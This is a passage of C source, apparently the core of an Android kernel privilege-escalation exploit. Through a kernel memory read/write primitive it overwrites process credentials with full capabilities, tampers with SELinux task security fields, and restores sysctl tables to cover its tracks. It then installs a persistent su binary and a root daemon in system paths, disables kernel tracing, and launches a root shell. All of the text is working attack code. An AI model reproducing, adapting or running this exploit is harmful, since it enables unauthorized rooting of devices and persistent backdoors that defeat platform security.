  uint32_t ints[96]; int cnt=0; int oracle_ok=0;
  for(int t=0;t<4 && !oracle_ok;t++){ if(oracle_setup()) oracle_ok=1; else printf("[-] oracle setup try=%d failed\n",t+1); }
  if(!oracle_ok) die("oracle setup failed");
  char cm[9]; int comm_ok=0;
  for(int t=0;t<8;t++){
    if(t==3 || t==6) oracle_setup();
    cnt=0; if(!oracle_read_ints(task+0x810ULL,ints,8,&cnt) || cnt<2){ printf("[-] comm oracle try=%d cnt=%d\n",t+1,cnt); continue; }
    memset(cm,0,sizeof cm); memcpy(cm,&ints[0],4); memcpy(cm+4,&ints[1],4);
    printf("[*] comm oracle try=%d bytes=%02x %02x %02x %02x %02x %02x %02x %02x\n",t+1,(unsigned char)cm[0],(unsigned char)cm[1],(unsigned char)cm[2],(unsigned char)cm[3],(unsigned char)cm[4],(unsigned char)cm[5],(unsigned char)cm[6],(unsigned char)cm[7]);
    if(strncmp(cm,"xpl_targ",8)==0){comm_ok=1;break;}
  }
  printf("[+] task comm  : %s\n",cm);
  if(!comm_ok) die("task comm mismatch");
  uint64_t cred=0;
  for(int t=0;t<8;t++){ cnt=0; if(!oracle_read_ints(task+0x800ULL,ints,8,&cnt) || cnt<2){ printf("[-] cred oracle cnt=%d try=%d\n",cnt,t+1); if(t==3||t==6) oracle_setup(); continue; } cred=((uint64_t)ints[1]<<32)|(uint64_t)ints[0]; if((cred>>48)==0xffffULL) break; printf("[-] cred read try=%d got %016llx\n",t+1,(unsigned long long)cred); }
  if((cred>>48)!=0xffffULL) die("bad cred pointer");
  printf("[+] cred        : 0x%016llx\n",(unsigned long long)cred);
  uint64_t sec=0;
  for(int t=0;t<8;t++){ cnt=0; if(!oracle_read_ints(cred+0x40,ints,64,&cnt) || cnt<16){ printf("[-] security oracle cnt=%d try=%d\n",cnt,t+1); continue; } sec=((uint64_t)ints[15]<<32)|(uint64_t)ints[14]; if((sec>>48)==0xffffULL) break; printf("[-] security ptr try=%d got %016llx\n",t+1,(unsigned long long)sec); }
  if((sec>>48)!=0xffffULL) die("bad security pointer");
  printf("[+] security    : 0x%016llx\n",(unsigned long long)sec);
  uint32_t orig_osid=0,orig_sid=0; int tsec_init=0;
  for(int t=0;t<6;t++){ cnt=0; if(!oracle_read_ints(sec,ints,8,&cnt)||cnt<2){ printf("[-] tsec initial oracle cnt=%d try=%d\n",cnt,t+1); continue; } orig_osid=ints[0]; orig_sid=ints[1]; tsec_init=1; break; }
  if(!tsec_init) die("cannot read initial tsec");
  printf("[+] tsec initial: osid=%u sid=%u\n",orig_osid,orig_sid);
  char caphex[32]; snprintf(caphex,sizeof caphex,"%s","ffffff80000000c7");
  printf("[*] temporary capability bootstrap value = %s\n",caphex);
  for(int w=0; w<2; w++) if(!write_qword(cred+0x38,caphex)) printf("[-] cap_eff bootstrap write failed\n");
  if(write_full(p2c[1],"g",1)!=1) die("signal child failed");
  printf("[*] signaled child; child resolves exact installd SID and performs id syscalls...\n");
  int id_ok=0;
  for(int i=0;i<3000;i++){ if(__atomic_load_n(&sh->id_done,__ATOMIC_ACQUIRE)||__atomic_load_n(&sh->attempt_done,__ATOMIC_ACQUIRE)) break; usleep(10000); }
  if(__atomic_load_n(&sh->id_done,__ATOMIC_ACQUIRE)) id_ok=1;
  if(!id_ok){ struct vmsg *mm=&sh->m; child_state(vpid,sh); printf("[-] setresgid failed r2=%d errno=%d stage=%d\n",mm->r2,mm->e2,sh->stage); die("setresgid failed with permissive policy"); }
  struct vmsg *m=&sh->m;
  printf("[+] child stage=%d ctx_after_sid=%s\n",sh->stage,m->ctx);
  printf("[+] syscall results: setresgid=%d(e%d) setgroups=%d(e%d) setresuid=%d(e%d)\n",m->r2,m->e2,m->r1,m->e1,m->r3,m->e3);
  printf("[+] victim ids: uid=%d euid=%d gid=%d egid=%d\n",m->uid,m->euid,m->gid,m->egid);
  if(m->r2!=0||m->r1!=0||m->r3!=0){ child_state(vpid,sh); die("id syscalls failed"); }
  uint64_t cred2=0; for(int t=0;t<8;t++){ cnt=0; if(!oracle_read_ints(task+0x800ULL,ints,8,&cnt)||cnt<2){ printf("[-] cred2 oracle cnt=%d\n",cnt); continue; } cred2=((uint64_t)ints[1]<<32)|(uint64_t)ints[0]; if((cred2>>48)==0xffffULL) break; printf("[-] cred2 read try=%d got %016llx\n",t+1,(unsigned long long)cred2); }
  if((cred2>>48)!=0xffffULL) die("bad cred2");
  printf("[+] new cred    : 0x%016llx\n",(unsigned long long)cred2);
  uint64_t sec2=0;
  for(int t=0;t<8;t++){ cnt=0; if(!oracle_read_ints(cred2+0x40,ints,64,&cnt)||cnt<16){ printf("[-] sec2 oracle cnt=%d\n",cnt); continue; } sec2=((uint64_t)ints[15]<<32)|(uint64_t)ints[14]; if((sec2>>48)==0xffffULL) break; printf("[-] sec2 ptr try=%d got %016llx\n",t+1,(unsigned long long)sec2); }
  if((sec2>>48)!=0xffffULL) die("bad security2 pointer");
  printf("[+] new security tsec: 0x%016llx\n",(unsigned long long)sec2);
  uint32_t actual_osid=0, actual_sid=0;
  for(int t=0;t<4;t++){ cnt=0; if(!oracle_read_ints(sec2,ints,8,&cnt)||cnt<2) continue; actual_osid=ints[0]; actual_sid=ints[1]; break; }
  printf("[+] exact current-boot installd SID = %u (kernel setcon resolution)\n",actual_sid);
  if(actual_sid==0) die("cannot read exact SID from new tsec");
  int exec_ok=0;
  for(int tries=0; tries<8 && !exec_ok; tries++){
    cnt=0; if(!oracle_read_ints(sec2+8,ints,8,&cnt)||cnt<2){ printf("[-] tsec exec verify oracle cnt=%d try=%d\n",cnt,tries+1); continue; }
    uint32_t exec_sid=ints[0], create_sid=ints[1];
    printf("[+] tsec exec_sid=%u create_sid=%u (try %d)\n",exec_sid,create_sid,tries+1);
    if(exec_sid==0 && create_sid==0){ exec_ok=1; break; }
    if(exec_sid!=0){ write_qword(sec2+8,ZERO_PTR); write_qword(sec2+8,ZERO_PTR); }
    if(create_sid!=0){ write_qword(sec2+12,ZERO_PTR); write_qword(sec2+12,ZERO_PTR); }
  }
  if(!exec_ok) die("tsec exec/create sid not zero");
  for(int round=0;round<2;round++){ write_qword(sec2+16,ZERO_PTR); write_qword(sec2+20,ZERO_PTR); }
  printf("[+] new tsec exec/create verified zero; keycreate/sockcreate repaired\n");
  printf("[*] writing full 41-bit capability mask via overlapping kernel writes...\n");
  const char *vlow="ffffff80ffffffff";
  const char *vhigh="ffffff80000001ff";
  uint64_t capf[5]={cred2+0x28,cred2+0x30,cred2+0x38,cred2+0x40,cred2+0x48};
  int capok=1;
  for(int i=0;i<5;i++){
    if(!write_qword(capf[i],vlow)) capok=0;
    if(!write_qword(capf[i]+4,vhigh)) capok=0;
    printf("[*] capability field +0x%llx written\n",(unsigned long long)(capf[i]-cred2));
  }
  if(!capok) die("full capability write failed");
  printf("[+] full capability mask 0x%s written to inh/permitted/effective/bounding/ambient\n",FULL_CAPS_HEX);
  printf("[*] restoring sysctl tables via precise writes...\n");
  char batch[1024];
  snprintf(batch,sizeof batch,
    "%llx:%llx,%llx:%llx,%llx:0,%llx:%llx",
    (unsigned long long)(g_base+ORACLE_DATA_FIELD),(unsigned long long)(g_base+ORACLE_ORIG_DATA),
    (unsigned long long)(g_base+ORACLE_CTL_FIELD),0x0000012400000004ULL,
    (unsigned long long)(g_base+0x3b66d98ULL),
    (unsigned long long)(g_base+0x3b66e88ULL),(unsigned long long)(g_base+0x3ed19a4ULL));
  int batch_ok=0;
  for(int t=0;t<3 && !batch_ok;t++){
    char *eb[]={"JER_HVC_BATCH",batch};
    if(!op_helper(eb,2)){ printf("[-] sysctl restore helper try=%d failed\n",t+1); continue; }
    if(helper_batch_ok(g_log,4)) batch_ok=1;
  }
  if(!batch_ok) die("sysctl table restore batch failed");
  printf("[+] random_table[0] and boot_id data pointers restored to original\n");
  int vok=0;
  for(int v=1; v<=3 && !vok; v++){
    if(v==1) __atomic_store_n(&sh->go2,1,__ATOMIC_RELEASE);
    else { __atomic_store_n(&sh->verify_done,0,__ATOMIC_RELEASE); __atomic_store_n(&sh->vgen,v-1,__ATOMIC_RELEASE); printf("[*] retry verify signal %d sent\n",v-1); }
    if(!wait_flag(&sh->verify_done,30000)){ child_state(vpid,sh); die("victim did not finish verification"); }
    printf("[+] verify try=%d ctx=%s data_ok=%d entries=%d names:%s\n",v,m->ctx,m->data_ok,m->data_n,m->data_names);
    printf("[*] child probes: stdout=%d(e%d) stderr=%d(e%d) enforce_write=%d\n",m->stdout_ret,m->stdout_errno,m->stderr_ret,m->stderr_errno,m->enforce_write_ret);
    if(m->data_ok) vok=1;
  }
  if(!vok) die("victim cannot list /data after full capability grant");
  printf("[+] final SELinux ctx: %s\n",m->ctx);
  printf("[+] final groups:"); for(int i=0;i<m->ngroups;i++) printf(" %d",m->groups[i]); printf("\n");
  printf("[*] ambient capability carries full mask into exec\n");
  if(!wait_flag(&sh->su_ready,30000)){ child_state(vpid,sh); die("su install/daemon setup timeout"); }
  if(m->pty_setup_errno!=0) printf("[*] su install diagnostic errno=%d\n",m->pty_setup_errno);
  int ready=0;
  for(int i=0;i<120 && !ready;i++){
    int s=socket(AF_UNIX,SOCK_STREAM|SOCK_CLOEXEC,0);
    if(s>=0){
      struct sockaddr_un sun; memset(&sun,0,sizeof sun); sun.sun_family=AF_UNIX;
      const char nm[]="\0jer_su_daemon"; size_t nl=sizeof(nm)-1; memcpy(sun.sun_path,nm,nl);
      socklen_t sl=(socklen_t)(offsetof(struct sockaddr_un,sun_path)+nl);
      if(connect(s,(struct sockaddr*)&sun,sl)==0) ready=1;
      close(s);
    }
    if(!ready) usleep(100000);
  }
  if(!ready){ child_state(vpid,sh); die("su daemon not ready"); }
  printf("[+] su command installed: /apex/com.android.art/bin/su and /data/local/tmp/su\n");
  printf("[+] resident root su daemon ready (pid=%d)\n",vpid);
  wrfile("/sys/kernel/tracing/tracing_on","0");
  wrfile("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable","0");
  printf("[+] auto-switching to su root shell (type exit to leave; su stays available in this boot)...\n");
  if(pm>=0) close(pm);
  close(p2c[1]);
  execl("/data/local/tmp/su","su",(char*)0);
  printf("[-] exec su client failed errno=%d\n",errno);
  return 1;
}
